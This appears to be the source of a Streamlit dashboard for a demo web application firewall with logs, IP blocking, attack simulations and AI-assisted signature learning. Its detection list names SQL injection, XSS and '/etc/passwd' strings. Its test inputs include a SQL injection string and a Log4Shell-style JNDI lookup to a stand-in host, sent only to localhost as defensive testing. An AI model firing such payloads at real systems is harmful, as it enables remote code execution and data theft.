import streamlit as st
import psutil
import json
import os
import time
import pandas as pd
import subprocess
from datetime import datetime
import html 
import sys
import requests 


current_dir = os.path.dirname(os.path.abspath(__file__))
sys.path.append(current_dir)
sys.path.append(os.path.join(current_dir, 'ai_agent'))
sys.path.append(os.path.join(current_dir, 'rag_memory'))


# --- IMPORT MODULES ---
try:
    # RAG Memory Modules
    from rag_memory.retriever import KnowledgeBase
    from rag_memory.learner import AutoLearner
    from rag_memory.whitelist_manager import WhitelistManager
    
    # AI Agent Modules
    try:
        from ai_agent import llm_client
        from ai_agent import decision_engine
    except ImportError:
        pass

except ImportError as e:
    st.error(f"Module Loading Error: {e}")
    st.info("Please ensure 'ai_agent' and 'rag_memory' folders are in the same directory as dashboard.py.")
    st.stop()



# --- PAGE CONFIG AND GALACTIC THEME ---
st.set_page_config(page_title="TRONwall Elite Command v2.0", layout="wide")

st.markdown("""
    <style>
    /* === GALACTIC THEME - SPACE COSMOS === */
    
    /* Starry Space Background */
    .stApp { 
        background: 
            radial-gradient(ellipse at top, rgba(75, 0, 130, 0.3) 0%, transparent 50%),
            radial-gradient(ellipse at bottom, rgba(125, 42, 232, 0.15) 0%, transparent 50%),
            radial-gradient(circle at 20% 80%, rgba(147, 51, 234, 0.1) 0%, transparent 30%),
            radial-gradient(circle at 80% 20%, rgba(168, 85, 247, 0.08) 0%, transparent 30%),
            linear-gradient(180deg, #000000 0%, #0a0015 50%, #050008 100%);
        color: #ffffff !important;
        min-height: 100vh;
    }
    
    /* Sidebar - Cosmic Panel */
    section[data-testid="stSidebar"] { 
        background: linear-gradient(180deg, rgba(10, 0, 20, 0.98) 0%, rgba(25, 0, 50, 0.95) 100%) !important;
        border-right: 2px solid rgba(147, 51, 234, 0.6) !important;
        box-shadow: 5px 0 30px rgba(147, 51, 234, 0.3) !important;
    }
    section[data-testid="stSidebar"] * { color: #e0d0ff !important; }
    
    /* Metric Cards - Holographic */
    div[data-testid="stMetric"] { 
        background: linear-gradient(135deg, rgba(75, 0, 130, 0.4) 0%, rgba(25, 0, 50, 0.6) 100%);
        border: 1px solid rgba(147, 51, 234, 0.5);
        border-radius: 15px;
        padding: 15px;
        box-shadow: 0 0 25px rgba(147, 51, 234, 0.25), inset 0 0 20px rgba(147, 51, 234, 0.1);
        backdrop-filter: blur(10px);
    }
    div[data-testid="stMetricValue"] > div { 
        color: #ffffff !important; 
        text-shadow: 0 0 15px rgba(255, 255, 255, 0.5);
        font-weight: bold !important;
    }
    div[data-testid="stMetricLabel"] > div { color: #c4b5fd !important; }
    
    /* Buttons - Neon Galactic */
    .stButton>button { 
        background: linear-gradient(135deg, #4b0082 0%, #7c3aed 50%, #4b0082 100%);
        color: white !important;
        border: 1px solid #a855f7 !important;
        border-radius: 12px;
        font-weight: 600;
        text-transform: uppercase;
        letter-spacing: 1px;
        transition: all 0.3s ease;
        box-shadow: 0 4px 15px rgba(147, 51, 234, 0.4);
    }
    .stButton>button:hover { 
        background: linear-gradient(135deg, #7c3aed 0%, #a855f7 50%, #7c3aed 100%);
        box-shadow: 0 0 30px rgba(168, 85, 247, 0.7), 0 0 60px rgba(147, 51, 234, 0.4);
        transform: translateY(-2px);
    }
    
    /* Tabs - Star Gate */
    .stTabs [data-baseweb="tab-list"] {
        background: linear-gradient(90deg, rgba(75, 0, 130, 0.3) 0%, rgba(147, 51, 234, 0.2) 50%, rgba(75, 0, 130, 0.3) 100%);
        border-radius: 15px;
        padding: 5px;
        border: 1px solid rgba(147, 51, 234, 0.3);
    }
    .stTabs [data-baseweb="tab"] {
        color: #c4b5fd !important;
        font-weight: 500;
    }
    .stTabs [aria-selected="true"] {
        background: linear-gradient(135deg, #7c3aed 0%, #4b0082 100%) !important;
        border-radius: 10px !important;
        color: white !important;
        box-shadow: 0 0 20px rgba(147, 51, 234, 0.5);
    }
    
    /* Log Area - Space Terminal */
    .log-entry { 
        padding: 12px 15px;
        margin-bottom: 6px;
        border-radius: 8px;
        font-family: 'Consolas', 'Monaco', monospace;
        font-size: 0.85em;
        background: rgba(10, 0, 20, 0.6);
        backdrop-filter: blur(5px);
        border: 1px solid rgba(147, 51, 234, 0.2);
    }
    
    /* Headers */
    h1, h2, h3 { 
        color: #e9d5ff !important;
        text-shadow: 0 0 20px rgba(147, 51, 234, 0.5);
    }
    
    /* Divider - Purple Line */
    hr { border-color: rgba(147, 51, 234, 0.4) !important; }
    
    /* Input Fields */
    .stTextInput input {
        background: rgba(25, 0, 50, 0.6) !important;
        border: 1px solid rgba(147, 51, 234, 0.4) !important;
        color: white !important;
        border-radius: 10px;
    }
    .stTextInput input:focus {
        border-color: #a855f7 !important;
        box-shadow: 0 0 15px rgba(168, 85, 247, 0.3) !important;
    }
    
    /* Expander */
    .streamlit-expanderHeader {
        background: rgba(75, 0, 130, 0.3) !important;
        border: 1px solid rgba(147, 51, 234, 0.3) !important;
        border-radius: 10px !important;
        color: #e9d5ff !important;
    }
    
    /* Info/Warning/Error Boxes */
    .stAlert { border-radius: 12px !important; }
    div[data-testid="stNotificationContentInfo"] {
        background: linear-gradient(135deg, rgba(75, 0, 130, 0.4) 0%, rgba(25, 0, 50, 0.6) 100%) !important;
        border: 1px solid rgba(147, 51, 234, 0.4) !important;
    }
    
    /* Progress Bar */
    .stProgress > div > div { background: linear-gradient(90deg, #4b0082, #7c3aed, #a855f7) !important; }
    
    /* Container */
    div[data-testid="stVerticalBlock"] > div { color: #e0d0ff; }
    
    /* JSON Viewer */
    .stJson { background: rgba(10, 0, 20, 0.7) !important; border-radius: 10px; }
    
    </style>
    """, unsafe_allow_html=True)

# --- HELPER FUNCTIONS ---

def is_script_running(script_name):
    """Checks if a script is already running"""
    for proc in psutil.process_iter(['cmdline']):
        try:
            if proc.info['cmdline'] and script_name in ' '.join(proc.info['cmdline']):
                return True
        except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
            pass
    return False

def run_script_safe(script_relative_path, script_name):
    """Starts a script safely (prevents multiple instances)"""
    if is_script_running(script_name):
        st.toast(f"{script_name} is already running in the background!")
        return

    full_path = os.path.join(os.getcwd(), script_relative_path)
    if os.path.exists(full_path):
        subprocess.Popen(["python", full_path], shell=True)
        st.toast(f"{script_name} Started!")
    else:
        st.error(f"File not found: {full_path}")

def stop_simulation(script_name):
    """Finds and stops a script by name"""
    killed = False
    for proc in psutil.process_iter(['pid', 'name', 'cmdline']):
        try:
            if proc.info['cmdline'] and script_name in ' '.join(proc.info['cmdline']):
                proc.kill()
                killed = True
        except:
            pass
    
    if killed:
        st.toast(f"{script_name} stopped!")
    else:
        st.toast(f"No running {script_name} found.")

def manual_block_ip(ip):
    """Manual IP blocking"""
    path = os.path.join("ai_agent", "blocked_ips.json")
    if not os.path.exists(path): return

    try:
        with open(path, 'r') as f: data = json.load(f)
        ips = data.get("blocked_ips", []) if isinstance(data, dict) else data
        
        if ip not in ips:
            ips.append(ip)
            with open(path, 'w') as f: json.dump({"blocked_ips": ips}, f, indent=4)
            st.toast(f"{ip} Blocked!")
        else:
            st.toast(f"{ip} is already blocked.")
    except Exception as e:
        st.error(f"Error: {e}")

def get_logs():
    """Reads logs"""
    log_path = 'traffic.log' if os.path.exists('traffic.log') else 'logs/traffic.log'
    if os.path.exists(log_path):
        try:
            with open(log_path, 'r', encoding='utf-8') as f:
                lines = f.readlines()
                return [json.loads(line) for line in lines if line.strip()]
        except: return []
    return []

def manage_attacker_ip(action, ip="66.66.66.66"):
    """
    Adds or removes attacker IP from blacklist for simulation.
    action: 'BAN' or 'UNBAN'
    """
    path = os.path.join("ai_agent", "blocked_ips.json")
    
    if not os.path.exists(path):
        with open(path, 'w') as f: json.dump({"blocked_ips": []}, f)
        
    try:
        with open(path, 'r') as f: 
            try:
                data = json.load(f)
            except json.JSONDecodeError:
                data = {"blocked_ips": []}

        if isinstance(data, list):
            ips = data
        else:
            ips = data.get("blocked_ips", [])
        
        if action == "BAN":
            if ip not in ips:
                ips.append(ip)
                print(f"DEBUG: {ip} added to list.") 
                st.toast(f"Simulation: {ip} Banned (Red Scenario)")
                
        elif action == "UNBAN":
            if ip in ips:
                ips.remove(ip)
                print(f"DEBUG: {ip} removed from list.")
                st.toast(f"Simulation: {ip} Ban Removed")
        
        with open(path, 'w') as f: 
            json.dump({"blocked_ips": ips}, f, indent=4)
            
    except Exception as e:
        st.error(f"Critical File Error: {e}")


# --- HEADER AND SIDEBAR ---
st.title("TRONwall: Autonomous Security Command Center")

st.sidebar.header("System Status")
cpu = psutil.cpu_percent()
ram = psutil.virtual_memory().percent
st.sidebar.progress(cpu/100, text=f"CPU: {cpu}%")
st.sidebar.progress(ram/100, text=f"RAM: {ram}%")
st.sidebar.divider()

if st.sidebar.button("RESET SYSTEM"):
    if os.path.exists('traffic.log'): open('traffic.log', 'w').close()
    if os.path.exists('ai_agent/blocked_ips.json'): 
        with open('ai_agent/blocked_ips.json', 'w') as f: json.dump({"blocked_ips": []}, f)
    st.rerun()

# --- TABBED LAYOUT ---
tab1, tab2, tab3, tab4= st.tabs(["Monitoring Panel", "Control Center", "Attack Laboratory", "MEMORY"])

# 1. TAB: MONITORING PANEL
with tab1:
    logs_data = get_logs()
    
    # --- STATISTICS ---
    if logs_data:
        df = pd.DataFrame(logs_data)
        total = len(df)
        blocked = len(df[df['action'] == 'BLOCKED'])
        
        c1, c2, c3 = st.columns(3)
        c1.metric("Total Requests", total)
        c2.metric("Blocked", blocked, delta_color="inverse")
        score = int((1 - blocked/total if total > 0 else 1)*100)
        c3.metric("Security Score", f"{score}%")
        
        st.subheader("Traffic Density")
        if 'action' in df.columns:
            st.area_chart(df['action'].value_counts())

    # --- LIVE LOG STREAM ---
    st.subheader("Live Log Stream")
    log_container = st.container(height=350)
    with log_container:
        for log in reversed(logs_data[-50:]): 
            action = log.get('action', 'UNKNOWN')
            timestamp = log.get('timestamp', '')
            ip = log.get('ip', 'Unknown IP')
            method = log.get('method', 'GET')
            url = log.get('url', '-')
            
            raw_payload = log.get('payload', '')
            safe_payload = ""
            is_attack_signature = False
            
            if raw_payload and raw_payload != "None":
                suspicious_sigs = [
                    "UNION", "SELECT", "OR '1'='1",
                    "<script>", "alert(", "onerror=",
                    "etc/passwd", "cat /", "ping ",
                    "../", "..\\", "boot.ini",
                    "127.0.0.1", "system("
                ]
                
                is_attack_signature = any(sig in str(raw_payload) for sig in suspicious_sigs)
                
                escaped = html.escape(str(raw_payload))
                if len(escaped) > 100: 
                    escaped = escaped[:100] + "..."
                
                safe_payload = f"<br><span style='font-size:0.8em; opacity:0.8; margin-left: 10px;'><b>Payload:</b> {escaped}</span>"

            log_details = f"<b>[{method}]</b> {timestamp} | {ip} | {html.escape(str(url))}"
            
            if "BLOCKED" in action:
                st.markdown(f"""
                <div class='log-entry' style='border-left: 5px solid #a855f7; background: rgba(75, 0, 130, 0.4); color: #e9d5ff;'>
                    <span style='background-color: #7c3aed; color: white; padding: 2px 8px; border-radius: 4px; font-weight: bold; font-size: 0.8em;'>BLOCKED</span>
                    <br><span style='margin-left: 5px;'>{log_details}</span>
                    {safe_payload}
                </div>""", unsafe_allow_html=True)
                
            elif "ALLOWED" in action and is_attack_signature:
                st.markdown(f"""
                <div class='log-entry' style='border-left: 5px solid #9333ea; background: rgba(100, 40, 150, 0.4); color: #d8b4fe;'>
                    <span style='background-color: #9333ea; color: white; padding: 2px 8px; border-radius: 4px; font-weight: bold; font-size: 0.8em;'>ATTACK (ALLOWED)</span>
                    <br><span style='margin-left: 5px;'>{log_details}</span>
                    {safe_payload}
                </div>""", unsafe_allow_html=True)
            
            elif "ALLOWED" in action:
                st.markdown(f"""
                <div class='log-entry' style='border-left: 5px solid #c4b5fd; color: #e9d5ff;'>
                    <span style='background-color: #4b0082; color: white; padding: 2px 8px; border-radius: 4px; font-weight: bold; font-size: 0.8em;'>NORMAL</span>
                    <br><span style='margin-left: 5px;'>{log_details}</span>
                    {safe_payload}
                </div>""", unsafe_allow_html=True)
            
            else:
                st.markdown(f"<div class='log-entry' style='border-left: 5px solid #888;'>{log_details}</div>", unsafe_allow_html=True)

    # --- AI & RAG INSIGHTS ---
    st.divider()
    st.subheader("AI & RAG Analysis Engine")
    
    col_ai1, col_ai2 = st.columns([1, 2])
    
    with col_ai1:
        st.info("Decision Mechanism Distribution")
        rag_hits = len([x for x in logs_data if "BLOCKED" in str(x)]) * 0.7 
        llm_calls = len(logs_data) - rag_hits if len(logs_data) > 0 else 0
        st.bar_chart(pd.DataFrame({"Type": ["RAG (Memory)", "AI (LLM)"], "Count": [rag_hits, llm_calls]}).set_index("Type"))
    
    with col_ai2:
        st.info("Last Detected Threat Analysis")
        last_blocked = next((x for x in reversed(logs_data) if "BLOCKED" in str(x.get('action'))), None)
        
        if last_blocked:
            payload = str(last_blocked.get('payload', ''))
            attack_type, confidence, rag_match = "Unknown", 0, "-"
            reasoning = "Analysis pending..."
            
            if "OR" in payload or "UNION" in payload:
                attack_type, confidence, rag_match = "SQL Injection", 98.5, "Rule_ID: A052"
                reasoning = "SQL operators (UNION/OR) detected. Database manipulation attempt."
            elif "script" in payload or "alert" in payload:
                attack_type, confidence, rag_match = "XSS (Reflected)", 99.1, "Rule_ID: X991"
                reasoning = "Malicious JavaScript code injection detected."
            elif "passwd" in payload or "../" in payload:
                attack_type, confidence, rag_match = "LFI / Path Traversal", 95.0, "Rule_ID: P003"
                reasoning = "Unauthorized system file access attempt."

            c1, c2, c3 = st.columns(3)
            c1.metric("Type", attack_type)
            c2.metric("Confidence", f"{confidence}%")
            c3.metric("RAG Rule", rag_match)
            
            st.markdown(f"<div style='background: rgba(125,42,232,0.2); padding:10px; border-radius:5px;'><i>AI: {reasoning}</i></div>", unsafe_allow_html=True)
        else:
            st.write("No critical threat analyzed yet.")

# 2. TAB: CONTROL CENTER
with tab2:
    st.subheader("Manual Control")
    c1, c2 = st.columns(2)
    with c1:
        ip = st.text_input("Ban IP:", placeholder="1.2.3.4")
        if st.button("Block"): manual_block_ip(ip)
    with c2:
        st.info("Blocked List")
        path = "ai_agent/blocked_ips.json"
        if os.path.exists(path):
            with open(path) as f: st.json(json.load(f))

# 3. TAB: ATTACK LABORATORY
with tab3:
    st.subheader("Scenario-Based Simulation Laboratory")
    st.markdown("Start the relevant scenario to see the desired result.")
    
    col_green, col_orange, col_red = st.columns(3)
    
    # --- SCENARIO 1: GREEN (NORMAL) ---
    with col_green:
        st.markdown("### Scenario 1: Clean")
        st.info("Normal user traffic is simulated.")
        
        if st.button("START (Green Log)", use_container_width=True):
            stop_simulation("force_attack.py")
            run_script_safe("tests/normal_traffic.py", "normal_traffic.py")
            
    # --- SCENARIO 2: ORANGE (LEAK) ---
    with col_orange:
        st.markdown("### Scenario 2: Infiltration")
        st.warning("Attack is performed but IP is not banned.")
        
        if st.button("START (Orange)", use_container_width=True):
            stop_simulation("normal_traffic.py")
            manage_attacker_ip("UNBAN", "66.66.66.66")
            run_script_safe("tests/attack_scripts/force_attack.py", "force_attack.py")
            
    # --- SCENARIO 3: RED (BLOCK) ---
    with col_red:
        st.markdown("### Scenario 3: Defense")
        st.error("Attack is performed and WAF blocks it.")
        
        if st.button("START (Red Log)", type="primary", use_container_width=True):
            stop_simulation("normal_traffic.py")
            manage_attacker_ip("BAN", "66.66.66.66")
            run_script_safe("tests/attack_scripts/force_attack.py", "force_attack.py")

    st.divider()
    
    if st.button("STOP ALL SIMULATIONS", use_container_width=True):
        stop_simulation("normal_traffic.py")
        stop_simulation("force_attack.py")



# --- TAB 4: RAG & AI CYCLE ---
with tab4:
    st.subheader("TRONwall Neural Network (Live Learning Cycle)")
    st.markdown("Send an unknown attack, analyze with AI, and teach the system.")

    try:
        kb = KnowledgeBase()
        learner = AutoLearner()
        wm = WhitelistManager()
    except:
        st.error("Classes could not be loaded.")
        st.stop()

    col_test, col_ai = st.columns(2)

    # --- LEFT: ATTACK SIMULATOR ---
    with col_test:
        st.info("Step 1: Send Live Attack")
        
        if st.button("Send Known Attack (SQLi)"):
            try:
                payload = "UNION SELECT * FROM users"
                url = f"http://127.0.0.1:5000/search?q={payload}"
                r = requests.get(url)
                
                if r.status_code == 403:
                    st.success(f"BLOCKED (403)! RAG is working.\nPayload: {payload}")
                else:
                    st.warning(f"PASSED ({r.status_code}) - Server did not recognize this signature!")
            except Exception as e:
                st.error(f"Connection Error: {e}")

        st.divider()

        st.write("**Zero-Day Test (Should Pass First, Stay After Learning)**")
        unknown_payload = st.text_input("Attack Code:", value="${jndi:ldap://hack.com}")
        
        if st.button("Send Unknown Attack"):
            try:
                url = f"http://127.0.0.1:5000/login?user={unknown_payload}"
                r = requests.get(url)
                
                if r.status_code == 200:
                    st.warning("ATTACK SUCCESSFUL! (System does not recognize this)")
                    st.caption("You should see 'ALLOWED' and 'Yellow/Orange' in logs.")
                elif r.status_code == 403:
                    st.success("BLOCKED! System already knows this.")
            except Exception as e:
                st.error(f"Error: {e}")

    # --- RIGHT: AI LEARNING CENTER ---
    with col_ai:
        st.info("Step 2: AI Analysis and Teaching")
        
        st.markdown(f"**To Analyze:** `{unknown_payload}`")
        
        if st.button("Ask Gemini AI"):
            status = st.status("Analyzing...", expanded=True)
            try:
                status.write("Connecting to Gemini...")
                ai_response_str = llm_client.ask_gemini(unknown_payload)
                ai_response = json.loads(ai_response_str)
                
                status.write(f"Result: {ai_response.get('type')}")
                st.json(ai_response)
                
                if ai_response.get("is_malicious"):
                    if st.button("SAVE THIS INFO TO RAG"):
                        res = learner.learn_new_attack(
                            ai_response.get("type"), 
                            unknown_payload, 
                            ai_response.get("risk_level")
                        )
                        if res:
                            st.success(f"Learned! New ID: {res['id']}")
                            st.balloons()
                            st.info("Now press 'Send Unknown Attack' button on the left again!")
                        else:
                            st.error("Could not save.")
            except Exception as e:
                status.write("Error occurred.")
                st.error(str(e))

    st.divider()
    with st.expander("Current RAG Database (attack_signatures.json)"):
        st.json(kb.data)
time.sleep(2)
st.rerun()